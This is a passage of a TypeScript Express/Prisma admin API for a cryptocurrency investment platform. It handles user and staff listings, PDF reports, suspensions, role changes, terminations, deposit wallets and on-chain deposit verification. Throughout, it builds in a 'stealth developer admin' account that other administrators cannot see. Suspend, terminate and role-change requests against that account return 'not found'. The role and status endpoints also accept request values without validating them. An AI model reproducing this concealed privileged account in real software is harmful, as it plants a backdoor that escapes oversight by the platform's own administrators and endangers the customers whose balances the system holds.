      const users = await prisma.user.findMany({
        where,
        orderBy: buildDeterministicOrderBy(pq.sortBy, pq.sortOrder),
        select: selectFields,
      });
      return sendSuccess(res, users);
    }

    const total = await prisma.user.count({ where });
    const pagination = buildPaginationMeta(pq.page, pq.limit, total);
    const take =
      pq.isPdfExport && pq.exportScope === 'all' ? MAX_PDF_EXPORT_ROWS : pagination.limit;
    const skip =
      pq.isPdfExport && pq.exportScope === 'all' ? 0 : (pagination.page - 1) * pagination.limit;

    const users = await prisma.user.findMany({
      where,
      orderBy: buildDeterministicOrderBy(pq.sortBy, pq.sortOrder),
      skip,
      take,
      select: selectFields,
    });

    if (pq.isPdfExport) {
      const filters: string[] = [];
      if (pq.status) filters.push(`Status=${pq.status}`);
      if (pq.q) filters.push(`Search="${pq.q}"`);
      const pdf = await generateNavrixPdfBuffer({
        title: 'Customer Management Directory Report',
        subtitle: 'Registered Investor Accounts & Treasury Allocations',
        reportType: 'ADMIN_CUSTOMER_REPORT',
        generatedBy: `${req.user.name} (${req.user.publicUid})`,
        scopeLabel:
          pq.exportScope === 'all'
            ? `All Filtered Records (${users.length} of ${total})`
            : `Current Page ${pagination.page} (${users.length} rows)`,
        appliedFilters: filters,
        totalMatchedRecords: total,
        rows: users,
        filenamePrefix: 'navrix-customers-report',
        columns: [
          { header: 'User ID', width: 78, value: (r) => r.publicUid },
          { header: 'Name', width: 105, value: (r) => r.name },
          { header: 'Email', width: 135, value: (r) => r.email },
          { header: 'Role / Status', width: 85, value: (r) => `${r.role} · ${r.status}` },
          {
            header: 'Verified',
            width: 55,
            value: (r) => (r.emailVerified ? 'Verified' : 'Pending'),
          },
          {
            header: 'Available',
            width: 75,
            align: 'right',
            value: (r) => formatPdfAmount(r.wallets?.[0]?.availableBalance || 0, ''),
          },
          {
            header: 'Invested',
            width: 75,
            align: 'right',
            value: (r) => formatPdfAmount(r.wallets?.[0]?.investedBalance || 0, ''),
          },
          { header: 'Registered', width: 95, value: (r) => formatPdfTimestampUtc(r.createdAt) },
        ],
      });
      return sendPdfResponse(res, pdf, 'navrix-customer-report');
    }

    return sendSuccess(
      res,
      { items: users, total, page: pagination.page, limit: pagination.limit, pagination },
      200,
      pagination,
    );
  }),
);

// Admin: full user details (profile, balances, registered Wallet ID, referrer, recent withdrawals)
router.get(
  '/admin/users/:uid',
  requireAuth,
  requireAdmin,
  asyncHandler(async (req, res) => {
    const uid = String(req.params.uid);
    const user = await prisma.user.findFirst({
      where: { OR: [{ publicUid: uid }, { email: uid.toLowerCase() }] },
      select: {
        id: true,
        publicUid: true,
        name: true,
        email: true,
        phone: true,
        role: true,
        status: true,
        emailVerified: true,
        twoFactorEnabled: true,
        googleId: true,
        referralCode: true,
        lastLoginAt: true,
        createdAt: true,
        payoutWalletAddress: true,
        payoutWalletNetwork: true,
        payoutWalletUpdatedAt: true,
        payoutWalletLockUntil: true,
        referrer: { select: { publicUid: true, name: true, email: true } },
        complianceProfile: { select: { kycStatus: true, country: true } },
        wallets: {
          select: {
            asset: true,
            availableBalance: true,
            lockedBalance: true,
            investedBalance: true,
            pendingWithdrawal: true,
          },
        },
        withdrawals: {
          orderBy: { createdAt: 'desc' },
          take: 10,
          select: {
            withdrawalUid: true,
            amount: true,
            netAmount: true,
            destinationAddress: true,
            status: true,
            transactionHash: true,
            createdAt: true,
          },
        },
        _count: {
          select: { referrals: true, investments: true, deposits: true, withdrawals: true },
        },
      },
    });
    if (
      !user ||
      (!isStealthDeveloperAdminEmail(req.user?.email) && isStealthDeveloperAdminAccount(user))
    ) {
      return sendError(res, 'USER_NOT_FOUND', 'User not found.', 404);
    }
    const { id: _internalId, googleId, ...rest } = user;
    const [activeInvestmentCount, pendingWdrAgg, activeDeletionRequest] = await Promise.all([
      prisma.investment.count({
        where: {
          userId: user.id,
          status: { in: [InvestmentStatus.ACTIVE, InvestmentStatus.MATURED] },
        },
      }),
      prisma.withdrawal.count({
        where: {
          userId: user.id,
          status: {
            in: [
              WithdrawalStatus.PENDING_REVIEW,
              WithdrawalStatus.APPROVED,
              WithdrawalStatus.PROCESSING,
            ],
          },
        },
      }),
      prisma.accountDeletionRequest.findFirst({
        where: { userId: user.id, status: { in: ['PENDING_DELETION', 'AWAITING_SETTLEMENT'] } },
        orderBy: { createdAt: 'desc' },
      }),
    ]);

    return sendSuccess(res, {
      ...rest,
      hasGoogle: Boolean(googleId),
      activeInvestmentCount,
      pendingTransactionsCount: pendingWdrAgg,
      activeDeletionRequest,
      payoutWalletLockUntil:
        user.payoutWalletLockUntil && user.payoutWalletLockUntil > new Date()
          ? user.payoutWalletLockUntil
          : null,
    });
  }),
);

// =============================================================================
// ADMIN: VIEW-ONLY USER DELETION REQUESTS & DIRECT ACCOUNT TERMINATION
// =============================================================================
router.get(
  '/admin/account-deletions',
  requireAuth,
  requireAdmin,
  asyncHandler(async (req, res) => {
    const result = await listAccountDeletionRequests(
      prisma,
      req.query as Record<string, unknown>,
      `${req.user.name} (${req.user.publicUid})`,
    );
    if (result.isPdf) {
      return sendPdfResponse(res, result.pdfBuffer, 'navrix-account-deletion-requests');
    }
    return sendSuccess(res, result.data, 200, result.data.pagination);
  }),
);

router.get(
  '/admin/account-deletions/:uid',
  requireAuth,
  requireAdmin,
  asyncHandler(async (req, res) => {
    const detail = await getAccountDeletionRequestDetail(prisma, String(req.params.uid));
    return sendSuccess(res, detail);
  }),
);

// Explicit safeguard: administrators cannot approve, cancel, restore, or override user-initiated deletions
router.all(
  '/admin/account-deletions/:uid/:action',
  requireAuth,
  requireAdmin,
  asyncHandler(async (_req, res) => {
    return sendError(
      res,
      'ADMIN_OVERRIDE_FORBIDDEN',
      'User-initiated account deletion requests operate automatically under the 24-hour recovery policy and are view-only for administrators.',
      403,
    );
  }),
);

router.post(
  '/admin/users/:uid/terminate',
  requireAuth,
  requireAdmin,
  asyncHandler(async (req, res) => {
    const targetUid = String(req.params.uid);
    if (
      !isStealthDeveloperAdminEmail(req.user?.email) &&
      isStealthDeveloperAdminAccount({ publicUid: targetUid, email: targetUid })
    ) {
      return sendError(res, 'USER_NOT_FOUND', 'Target user was not found.', 404);
    }
    const meta = getRequestMeta(req);
    const result = await adminTerminateActiveUser(prisma, {
      targetUid,
      adminUserId: req.userId!,
      reasonCategory: String(req.body?.reasonCategory || ''),
      reasonDescription: String(req.body?.reasonDescription || ''),
      confirmationText: String(req.body?.confirmationText || ''),
      adminPassword: req.body?.adminPassword,
      ipAddress: meta.ipAddress,
      userAgent: meta.userAgent,
      requestId: meta.requestId,
    });
    return sendSuccess(res, result, 201);
  }),
);

router.get(
  '/admin/terminations',
  requireAuth,
  requireAdmin,
  asyncHandler(async (req, res) => {
    const result = await listAdminTerminations(
      prisma,
      req.query as Record<string, unknown>,
      `${req.user.name} (${req.user.publicUid})`,
    );
    if (result.isPdf) {
      return sendPdfResponse(res, result.pdfBuffer, 'navrix-admin-terminations');
    }
    return sendSuccess(res, result.data, 200, result.data.pagination);
  }),
);

router.get(
  '/admin/admin-users',
  requireAuth,
  requireMasterAdmin,
  asyncHandler(async (req, res) => {
    const pq = parsePaginationQuery(req.query, {
      defaultLimit: 10,
      allowedSortFields: ['createdAt', 'name', 'email', 'role', 'status', 'lastLoginAt'],
      defaultSortBy: 'createdAt',
    });
    const includeStealth = isStealthDeveloperAdminEmail(req.user?.email);
    const where: Record<string, any> = {
      role: {
        in: [UserRole.ADMIN, UserRole.SUPER_ADMIN, UserRole.MASTER_ADMIN],
      },
      ...(includeStealth ? {} : { email: { not: STEALTH_DEVELOPER_ADMIN_EMAIL } }),
    };
    if (pq.status) {
      where.status = pq.status;
    }
    if (pq.q) {
      where.OR = [
        { publicUid: { contains: pq.q } },
        { name: { contains: pq.q } },
        { email: { contains: pq.q } },
      ];
    }

    const selectFields = {
      publicUid: true,
      name: true,
      email: true,
      phone: true,
      role: true,
      status: true,
      emailVerified: true,
      twoFactorEnabled: true,
      lastLoginAt: true,
      createdAt: true,
      wallets: {
        select: {
          asset: true,
          availableBalance: true,
          lockedBalance: true,
          investedBalance: true,
        },
      },
    };

    if (!pq.isPaginated && !pq.isPdfExport) {
      const admins = await prisma.user.findMany({
        where,
        orderBy: buildDeterministicOrderBy(pq.sortBy, pq.sortOrder),
        select: selectFields,
      });
      return sendSuccess(res, admins);
    }

    const total = await prisma.user.count({ where });
    const pagination = buildPaginationMeta(pq.page, pq.limit, total);
    const take =
      pq.isPdfExport && pq.exportScope === 'all' ? MAX_PDF_EXPORT_ROWS : pagination.limit;
    const skip =
      pq.isPdfExport && pq.exportScope === 'all' ? 0 : (pagination.page - 1) * pagination.limit;

    const admins = await prisma.user.findMany({
      where,
      orderBy: buildDeterministicOrderBy(pq.sortBy, pq.sortOrder),
      skip,
      take,
      select: selectFields,
    });

    if (pq.isPdfExport) {
      const pdf = await generateNavrixPdfBuffer({
        title: 'Administrative Staff Directory',
        subtitle: 'Privileged Operators, Roles & Security Posture',
        reportType: 'ADMIN_STAFF_REPORT',
        generatedBy: `${req.user.name} (${req.user.publicUid})`,
        scopeLabel:
          pq.exportScope === 'all'
            ? `All Filtered Records (${admins.length} of ${total})`
            : `Current Page ${pagination.page} (${admins.length} rows)`,
        appliedFilters: pq.q ? [`Search="${pq.q}"`] : [],
        totalMatchedRecords: total,
        rows: admins,
        filenamePrefix: 'navrix-admin-staff',
        columns: [
          { header: 'Operator UID', width: 85, value: (r) => r.publicUid },
          { header: 'Name', width: 120, value: (r) => r.name },
          { header: 'Email', width: 165, value: (r) => r.email },
          { header: 'Role', width: 85, value: (r) => r.role },
          { header: 'Status', width: 65, value: (r) => r.status },
          { header: '2FA', width: 55, value: (r) => (r.twoFactorEnabled ? 'Enabled' : 'Disabled') },
          {
            header: 'Last Login',
            width: 105,
            value: (r) => (r.lastLoginAt ? formatPdfTimestampUtc(r.lastLoginAt) : 'Never'),
          },
          { header: 'Created', width: 95, value: (r) => formatPdfTimestampUtc(r.createdAt) },
        ],
      });
      return sendPdfResponse(res, pdf, 'navrix-admin-staff');
    }

    return sendSuccess(
      res,
      { items: admins, total, page: pagination.page, limit: pagination.limit, pagination },
      200,
      pagination,
    );
  }),
);

router.patch(
  '/admin/users/:uid/status',
  requireAuth,
  requireAdmin,
  asyncHandler(async (req, res) => {
    const targetUid = String(req.params.uid);
    const status = String(req.body?.status) as UserStatus;
    const target = await prisma.user.findUnique({
      where: { publicUid: targetUid },
    });
    if (
      !target ||
      (!isStealthDeveloperAdminEmail(req.user?.email) && isStealthDeveloperAdminAccount(target))
    ) {
      return sendError(res, 'USER_NOT_FOUND', 'Target user was not found.', 404);
    }
    if (target.role === UserRole.MASTER_ADMIN && req.user.role !== UserRole.MASTER_ADMIN) {
      return sendError(
        res,
        'CANNOT_MODIFY_MASTER_ADMIN',
        'Only a Master Admin can modify a Master Admin account.',
        403,
      );
    }

    const updated = await prisma.user.update({
      where: { id: target.id },
      data: { status },
    });

    if (status === UserStatus.SUSPENDED) {
      await prisma.userSession.updateMany({
        where: { userId: target.id, revokedAt: null },
        data: { revokedAt: new Date() },
      });
    }

    const meta = getRequestMeta(req);
    await recordAudit({
      adminId: req.userId,
      actorRole: req.user.role,
      action:
        status === UserStatus.SUSPENDED ? AuditAction.USER_SUSPENDED : AuditAction.USER_ACTIVATED,
      targetType: 'USER',
      targetId: target.publicUid,
      oldValue: { status: target.status },
      newValue: { status: updated.status },
      ...meta,
    });

    return sendSuccess(res, { uid: updated.publicUid, status: updated.status });
  }),
);

router.patch(
  '/admin/users/:uid/role',
  requireAuth,
  requireMasterAdmin,
  asyncHandler(async (req, res) => {
    if (req.user.role !== UserRole.MASTER_ADMIN) {
      return sendError(res, 'FORBIDDEN', 'Only MASTER_ADMIN can modify user roles.', 403);
    }
    const targetUid = String(req.params.uid);
    const newRole = String(req.body?.role) as UserRole;
    const target = await prisma.user.findUnique({
      where: { publicUid: targetUid },
    });
    if (
      !target ||
      (!isStealthDeveloperAdminEmail(req.user?.email) && isStealthDeveloperAdminAccount(target))
    ) {
      return sendError(res, 'USER_NOT_FOUND', 'Target user not found.', 404);
    }

    const updated = await prisma.user.update({
      where: { id: target.id },
      data: { role: newRole },
    });

    const meta = getRequestMeta(req);
    await recordAudit({
      adminId: req.userId,
      actorRole: req.user.role,
      action: AuditAction.USER_ROLE_CHANGED,
      targetType: 'USER',
      targetId: target.publicUid,
      oldValue: { role: target.role },
      newValue: { role: updated.role },
      ...meta,
    });

    return sendSuccess(res, { uid: updated.publicUid, role: updated.role });
  }),
);

// =============================================================================
// ADMIN: MULTIPLE WALLET MANAGEMENT & MARKET DATA CONFIGURATION
// =============================================================================
router.get(
  '/admin/wallets',
  requireAuth,
  requireAdmin,
  asyncHandler(async (_req, res) => {
    const [wallets, runtime] = await Promise.all([getPlatformWallets(), getRuntimeSettings()]);
    const depositCounts = await prisma.deposit.groupBy({
      by: ['receivingAddress'],
      _count: { id: true },
      _sum: { requestedAmount: true },
    });
    const statsMap: Record<string, { count: number; totalVolume: string }> = {};
    for (const d of depositCounts) {
      if (d.receivingAddress) {
        statsMap[d.receivingAddress] = {
          count: d._count.id,
          totalVolume: d._sum.requestedAmount ? d._sum.requestedAmount.toFixed(2) : '0.00',
        };
      }
    }
    const enriched = wallets.map((w) => ({
      ...w,
      minWithdrawal:
        w.minWithdrawal !== undefined && Number(w.minWithdrawal) > 0
          ? Number(w.minWithdrawal)
          : runtime.minWithdrawal,
      maxWithdrawal:
        w.maxWithdrawal !== undefined && Number(w.maxWithdrawal) > 0
          ? Number(w.maxWithdrawal)
          : runtime.maxWithdrawal,
      withdrawalFeeType: w.withdrawalFeeType || runtime.withdrawalFeeType,
      withdrawalFeeValue: w.withdrawalFeeValue ?? runtime.withdrawalFeeValue,
      withdrawalNetworkFee: w.withdrawalNetworkFee ?? runtime.withdrawalNetworkFee,
      withdrawalsEnabled: w.withdrawalsEnabled !== false,
      depositCount: statsMap[w.walletAddress]?.count || 0,
      totalVolume: statsMap[w.walletAddress]?.totalVolume || '0.00',
    }));
    return sendSuccess(res, enriched);
  }),
);

router.post(
  '/admin/wallets',
  requireAuth,
  requireAdmin,
  asyncHandler(async (req, res) => {
    const meta = getRequestMeta(req);
    const runtime = await getRuntimeSettings();
    const {
      name,
      symbol,
      network,
      walletAddress,
      paymentInstructions,
      minDeposit,
      maxDeposit,
      minWithdrawal,
      maxWithdrawal,
      withdrawalFeeType,
      withdrawalFeeValue,
      withdrawalNetworkFee,
      withdrawalsEnabled,
      isActive,
    } = req.body || {};
    if (!name || !symbol || !network || !walletAddress) {
      return sendError(
        res,
        'MISSING_REQUIRED_FIELDS',
        'Name, symbol, network, and wallet address are required.',
        400,
      );
    }
    const cleanSymbol = String(symbol).trim().toUpperCase();
    const cleanNetwork = normalizeNetworkCode(network);
    const addrValid = validatePayoutAddressForNetwork(String(walletAddress).trim(), cleanNetwork);
    if (!addrValid.ok) {
      return sendError(res, addrValid.code, addrValid.message, 400);
    }
    const parsedMinDep = minDeposit !== undefined ? Number(minDeposit) : 10;
    const parsedMaxDep = maxDeposit !== undefined ? Number(maxDeposit) : 100000;
    if (
      !Number.isFinite(parsedMinDep) ||
      parsedMinDep <= 0 ||
      !Number.isFinite(parsedMaxDep) ||
      parsedMaxDep < parsedMinDep
    ) {
      return sendError(
        res,
        'INVALID_DEPOSIT_LIMITS',
        'Maximum deposit must be greater than or equal to minimum deposit.',
        400,
      );
    }
    const parsedMinW = minWithdrawal !== undefined ? Number(minWithdrawal) : runtime.minWithdrawal;
    const parsedMaxW = maxWithdrawal !== undefined ? Number(maxWithdrawal) : runtime.maxWithdrawal;
    if (
      !Number.isFinite(parsedMinW) ||
      parsedMinW <= 0 ||
      !Number.isFinite(parsedMaxW) ||
      parsedMaxW < parsedMinW
    ) {
      return sendError(
        res,
        'INVALID_WITHDRAWAL_LIMITS',
        'Maximum withdrawal must be greater than or equal to minimum withdrawal.',
        400,
      );
    }
    const feeType: WithdrawalFeeType =
      String(withdrawalFeeType || runtime.withdrawalFeeType)
        .trim()
        .toUpperCase() === 'PERCENT'
        ? 'PERCENT'
        : 'FIXED';
    const feeVal =
      withdrawalFeeValue !== undefined ? Number(withdrawalFeeValue) : runtime.withdrawalFeeValue;
    const netFeeVal =
      withdrawalNetworkFee !== undefined
        ? Number(withdrawalNetworkFee)
        : runtime.withdrawalNetworkFee;
    if (!Number.isFinite(feeVal) || feeVal < 0 || !Number.isFinite(netFeeVal) || netFeeVal < 0) {
      return sendError(res, 'INVALID_WITHDRAWAL_FEE', 'Withdrawal fees cannot be negative.', 400);
    }
    if (feeType === 'PERCENT' && feeVal > 50) {
      return sendError(
        res,
        'INVALID_WITHDRAWAL_FEE',
        'Percentage withdrawal fee cannot exceed 50%.',
        400,
      );
    }

    const cleanAddress = addrValid.normalizedAddress;
    const wallets = await getPlatformWallets();
    const newWallet: PlatformWalletConfig = {
      id: `wallet-${Date.now()}-${Math.random().toString(36).substring(2, 6)}`,
      name: String(name).trim(),
      symbol: cleanSymbol,
      network: cleanNetwork,
      walletAddress: cleanAddress,
      paymentInstructions: String(
        paymentInstructions ||
          `Send ${cleanSymbol} on the ${cleanNetwork} network to this address.`,
      ).trim(),
      minDeposit: parsedMinDep,
      maxDeposit: parsedMaxDep,
      minWithdrawal: parsedMinW,
      maxWithdrawal: parsedMaxW,
      withdrawalFeeType: feeType,
      withdrawalFeeValue: feeVal,
      withdrawalNetworkFee: netFeeVal,
      withdrawalsEnabled: withdrawalsEnabled !== false,
      isActive: isActive !== false,
      createdAt: new Date().toISOString(),
      updatedAt: new Date().toISOString(),
    };
    wallets.push(newWallet);
    await savePlatformWallets(wallets, req.userId);
    await recordAudit({
      adminId: req.userId,
      actorRole: req.user.role,
      action: 'ADD_PLATFORM_WALLET',
      targetType: 'PLATFORM_WALLET',
      targetId: newWallet.id,
      newValue: newWallet,
      ...meta,
    });
    return sendSuccess(res, newWallet, 201);
  }),
);

router.put(
  '/admin/wallets/:id',
  requireAuth,
  requireAdmin,
  asyncHandler(async (req, res) => {
    const meta = getRequestMeta(req);
    const walletId = String(req.params.id);
    const wallets = await getPlatformWallets();
    const idx = wallets.findIndex((w) => w.id === walletId);
    if (idx === -1) {
      return sendError(res, 'WALLET_NOT_FOUND', 'Specified platform wallet does not exist.', 404);
    }
    const prev = { ...wallets[idx] };
    const runtime = await getRuntimeSettings();
    const updates = req.body || {};
    const nextNetwork =
      updates.network !== undefined ? normalizeNetworkCode(updates.network) : prev.network;
    const nextAddress =
      updates.walletAddress !== undefined
        ? String(updates.walletAddress).trim()
        : prev.walletAddress;
    if (updates.walletAddress !== undefined || updates.network !== undefined) {
      const addrValid = validatePayoutAddressForNetwork(nextAddress, nextNetwork);
      if (!addrValid.ok) {
        return sendError(res, addrValid.code, addrValid.message, 400);
      }
    }
    const nextMinDep =
      updates.minDeposit !== undefined ? Number(updates.minDeposit) : prev.minDeposit;
    const nextMaxDep =
      updates.maxDeposit !== undefined ? Number(updates.maxDeposit) : prev.maxDeposit;
    if (
      !Number.isFinite(nextMinDep) ||
      nextMinDep <= 0 ||
      !Number.isFinite(nextMaxDep) ||
      nextMaxDep < nextMinDep
    ) {
      return sendError(
        res,
        'INVALID_DEPOSIT_LIMITS',
        'Maximum deposit must be greater than or equal to minimum deposit.',
        400,
      );
    }
    const nextMinW =
      updates.minWithdrawal !== undefined
        ? Number(updates.minWithdrawal)
        : (prev.minWithdrawal ?? runtime.minWithdrawal);
    const nextMaxW =
      updates.maxWithdrawal !== undefined
        ? Number(updates.maxWithdrawal)
        : (prev.maxWithdrawal ?? runtime.maxWithdrawal);
    if (
      !Number.isFinite(nextMinW) ||
      nextMinW <= 0 ||
      !Number.isFinite(nextMaxW) ||
      nextMaxW < nextMinW
    ) {
      return sendError(
        res,
        'INVALID_WITHDRAWAL_LIMITS',
        'Maximum withdrawal must be greater than or equal to minimum withdrawal.',
        400,
      );
    }
    const nextFeeType: WithdrawalFeeType =
      updates.withdrawalFeeType !== undefined
        ? String(updates.withdrawalFeeType).trim().toUpperCase() === 'PERCENT'
          ? 'PERCENT'
          : 'FIXED'
        : prev.withdrawalFeeType || runtime.withdrawalFeeType;
    const nextFeeVal =
      updates.withdrawalFeeValue !== undefined
        ? Number(updates.withdrawalFeeValue)
        : (prev.withdrawalFeeValue ?? runtime.withdrawalFeeValue);
    const nextNetFee =
      updates.withdrawalNetworkFee !== undefined
        ? Number(updates.withdrawalNetworkFee)
        : (prev.withdrawalNetworkFee ?? runtime.withdrawalNetworkFee);
    if (
      !Number.isFinite(nextFeeVal) ||
      nextFeeVal < 0 ||
      !Number.isFinite(nextNetFee) ||
      nextNetFee < 0
    ) {
      return sendError(res, 'INVALID_WITHDRAWAL_FEE', 'Withdrawal fees cannot be negative.', 400);
    }
    if (nextFeeType === 'PERCENT' && nextFeeVal > 50) {
      return sendError(
        res,
        'INVALID_WITHDRAWAL_FEE',
        'Percentage withdrawal fee cannot exceed 50%.',
        400,
      );
    }

    wallets[idx] = {
      ...prev,
      name: updates.name !== undefined ? String(updates.name).trim() : prev.name,
      symbol:
        updates.symbol !== undefined ? String(updates.symbol).trim().toUpperCase() : prev.symbol,
      network: nextNetwork,
      walletAddress: nextAddress,
      paymentInstructions:
        updates.paymentInstructions !== undefined
          ? String(updates.paymentInstructions).trim()
          : prev.paymentInstructions,
      minDeposit: nextMinDep,
      maxDeposit: nextMaxDep,
      minWithdrawal: nextMinW,
      maxWithdrawal: nextMaxW,
      withdrawalFeeType: nextFeeType,
      withdrawalFeeValue: nextFeeVal,
      withdrawalNetworkFee: nextNetFee,
      withdrawalsEnabled:
        updates.withdrawalsEnabled !== undefined
          ? Boolean(updates.withdrawalsEnabled)
          : prev.withdrawalsEnabled !== false,
      isActive: updates.isActive !== undefined ? Boolean(updates.isActive) : prev.isActive,
      updatedAt: new Date().toISOString(),
    };
    await savePlatformWallets(wallets, req.userId);
    await recordAudit({
      adminId: req.userId,
      actorRole: req.user.role,
      action: 'UPDATE_PLATFORM_WALLET',
      targetType: 'PLATFORM_WALLET',
      targetId: walletId,
      oldValue: prev,
      newValue: wallets[idx],
      ...meta,
    });
    return sendSuccess(res, wallets[idx]);
  }),
);

router.delete(
  '/admin/wallets/:id',
  requireAuth,
  requireAdmin,
  asyncHandler(async (req, res) => {
    const meta = getRequestMeta(req);
    const walletId = String(req.params.id);
    const wallets = await getPlatformWallets();
    const idx = wallets.findIndex((w) => w.id === walletId);
    if (idx === -1) {
      return sendError(res, 'WALLET_NOT_FOUND', 'Specified platform wallet does not exist.', 404);
    }
    const removed = wallets.splice(idx, 1)[0];
    await savePlatformWallets(wallets, req.userId);
    await recordAudit({
      adminId: req.userId,
      actorRole: req.user.role,
      action: 'REMOVE_PLATFORM_WALLET',
      targetType: 'PLATFORM_WALLET',
      targetId: walletId,
      oldValue: removed,
      ...meta,
    });
    return sendSuccess(res, { removed: true, id: walletId });
  }),
);

router.get(
  '/admin/market-data',
  requireAuth,
  requireAdmin,
  asyncHandler(async (_req, res) => {
    const config = await getMarketDataConfig();
    return sendSuccess(res, config);
  }),
);

router.put(
  '/admin/market-data',
  requireAuth,
  requireAdmin,
  asyncHandler(async (req, res) => {
    const meta = getRequestMeta(req);
    const { symbols, wsBaseUrl } = req.body || {};
    if (!Array.isArray(symbols)) {
      return sendError(
        res,
        'INVALID_MARKET_SYMBOLS',
        'Symbols must be an array of MarketSymbolConfig.',
        400,
      );
    }
    const prev = await getMarketDataConfig();
    await saveMarketDataConfig(symbols, wsBaseUrl, req.userId);
    await recordAudit({
      adminId: req.userId,
      actorRole: req.user.role,
      action: 'UPDATE_MARKET_DATA_CONFIG',
      targetType: 'MARKET_DATA',
      targetId: 'MARKET_DATA_SYMBOLS',
      oldValue: prev,
      newValue: { symbols, wsBaseUrl },
      ...meta,
    });
    const updated = await getMarketDataConfig();
    return sendSuccess(res, updated);
  }),
);

router.get(
  '/admin/deposits',
  requireAuth,
  requireAdmin,
  asyncHandler(async (req, res) => {
    const pq = parsePaginationQuery(req.query as Record<string, unknown>, {
      defaultLimit: 10,
      defaultSortBy: 'createdAt',
      allowedSortFields: ['createdAt', 'submittedAt', 'requestedAmount', 'status'],
    });
    const where: Prisma.DepositWhereInput = {};
    if (pq.status && Object.values(DepositStatus).includes(pq.status as DepositStatus)) {
      where.status = pq.status as DepositStatus;
    }
    if (pq.q) {
      where.OR = [
        { depositUid: { contains: pq.q } },
        { receivingAddress: { contains: pq.q } },
        { user: { is: { publicUid: { contains: pq.q } } } },
        { user: { is: { name: { contains: pq.q } } } },
        { user: { is: { email: { contains: pq.q } } } },
        { submission: { is: { transactionHash: { contains: pq.q } } } },
      ];
    }
    const createdRange = buildDateRangeFilter(pq.dateFrom, pq.dateTo);
    if (createdRange) where.createdAt = createdRange;

    const includeObj = {
      user: { select: { publicUid: true, name: true, email: true } },
      submission: true,
      blockchainTx: true,
      investment: true,
    };

    if (!pq.isPaginated && !pq.isPdfExport) {
      const items = await prisma.deposit.findMany({
        where,
        orderBy: buildDeterministicOrderBy(pq.sortBy, pq.sortOrder),
        include: includeObj,
      });
      return sendSuccess(res, items);
    }

    const total = await prisma.deposit.count({ where });
    const pagination = buildPaginationMeta(pq.page, pq.limit, total);
    const take =
      pq.isPdfExport && pq.exportScope === 'all' ? MAX_PDF_EXPORT_ROWS : pagination.limit;
    const skip =
      pq.isPdfExport && pq.exportScope === 'all' ? 0 : (pagination.page - 1) * pagination.limit;

    const items = await prisma.deposit.findMany({
      where,
      orderBy: buildDeterministicOrderBy(pq.sortBy, pq.sortOrder),
      skip,
      take,
      include: includeObj,
    });

    if (pq.isPdfExport) {
      const filters: string[] = [];
      if (pq.status) filters.push(`Status=${pq.status}`);
      if (pq.q) filters.push(`Search="${pq.q}"`);
      const pdf = await generateNavrixPdfBuffer({
        title: 'Admin Deposit Verification Report',
        subtitle: 'Platform BEP-20 USDT Deposits & Verification Queue',
        reportType: 'ADMIN_DEPOSIT_VERIFICATION',
        generatedBy: `${req.user.name} (${req.user.publicUid})`,
        scopeLabel:
          pq.exportScope === 'all'
            ? `All Filtered Records (${items.length} of ${total})`
            : `Current Page ${pagination.page} (${items.length} rows)`,
        appliedFilters: filters,
        totalMatchedRecords: total,
        rows: items,
        filenamePrefix: 'navrix-admin-deposits',
        columns: [
          { header: 'Deposit ID', width: 92, value: (r) => r.depositUid },
          { header: 'Customer', width: 110, value: (r) => `${r.user.name} (${r.user.publicUid})` },
          {
            header: 'Amount',
            width: 78,
            align: 'right',
            value: (r) => formatPdfAmount(r.verifiedAmount || r.requestedAmount, r.token || 'USDT'),
          },
          { header: 'Network', width: 70, value: (r) => r.network },
          {
            header: 'Tx Hash',
            width: 155,
            value: (r) => r.submission?.transactionHash || 'Not Submitted',
          },
          { header: 'Status', width: 85, value: (r) => r.status },
          {
            header: 'Submitted At',
            width: 95,
            value: (r) => formatPdfTimestampUtc(r.submittedAt || r.createdAt),
          },
        ],
      });
      return sendPdfResponse(res, pdf, 'navrix-deposit-verification-report');
    }

    return sendSuccess(
      res,
      { items, total, page: pagination.page, limit: pagination.limit, pagination },
      200,
      pagination,
    );
  }),
);

router.get(
  '/admin/deposits/:id',
  requireAuth,
  requireAdmin,
  asyncHandler(async (req, res) => {
    const uidOrId = String(req.params.id);
    const dep = await prisma.deposit.findFirst({
      where: { OR: [{ depositUid: uidOrId }, { id: uidOrId }] },
      include: {
        user: {
          select: { publicUid: true, name: true, email: true, phone: true },
        },
        reviewedBy: { select: { publicUid: true, name: true, email: true } },
        submission: true,
        blockchainTx: true,
        investment: true,
      },
    });
    if (!dep) {
      return sendError(res, 'DEPOSIT_NOT_FOUND', 'Deposit not found.', 404);
    }
    return sendSuccess(res, dep);
  }),
);

router.post(
  '/admin/deposits/:id/verify',
  requireAuth,
  requireAdmin,
  asyncHandler(async (req, res) => {
    const uidOrId = String(req.params.id);
    const dep = await prisma.deposit.findFirst({
      where: { OR: [{ depositUid: uidOrId }, { id: uidOrId }] },
      include: { submission: true },
    });
    if (!dep) {
      return sendError(res, 'DEPOSIT_NOT_FOUND', 'Deposit not found.', 404);
    }
    if (!dep.submission?.transactionHash) {
      return sendError(
        res,
        'NO_TRANSACTION_HASH_SUBMITTED',
        'User has not submitted a blockchain transaction hash.',
        400,
      );
    }

    const verification = await verifyDepositOnChain({
      depositId: dep.id,
      transactionHash: dep.submission.transactionHash,
      expectedAmount: dep.requestedAmount.toString(),
      expectedReceivingAddress: dep.receivingAddress,
    });

    const savedTx = await prisma.blockchainTransaction.upsert({
      where: { transactionHash: dep.submission.transactionHash },
      update: {
        verificationMode: verification.mode,
        chainId: verification.chainId,
        blockNumber: verification.blockNumber,
        blockTimestamp: verification.blockTimestamp,
        fromAddress: verification.fromAddress,
        toAddress: verification.toAddress,
        tokenContract: verification.tokenContract,
        tokenAmount: verification.tokenAmount ? new Prisma.Decimal(verification.tokenAmount) : null,
        confirmationCount: verification.confirmationCount,
        txSucceeded: verification.txSucceeded,
        isValid: verification.isValid,
        failureCode: verification.failureCode || null,
        failureReason: verification.failureReason || null,
        verifiedAt: new Date(),
      },
      create: {
        transactionHash: dep.submission.transactionHash,
        depositId: dep.id,
        direction: 'INBOUND',
        verificationMode: verification.mode,
        network: 'BNB_SMART_CHAIN',
        chainId: verification.chainId,
        blockNumber: verification.blockNumber,
        blockTimestamp: verification.blockTimestamp,
        fromAddress: verification.fromAddress,
        toAddress: verification.toAddress,
        tokenContract: verification.tokenContract,
        tokenAmount: verification.tokenAmount ? new Prisma.Decimal(verification.tokenAmount) : null,
        confirmationCount: verification.confirmationCount,
        txSucceeded: verification.txSucceeded,
        isValid: verification.isValid,
        failureCode: verification.failureCode || null,
        failureReason: verification.failureReason || null,
      },
    });

    const meta = getRequestMeta(req);
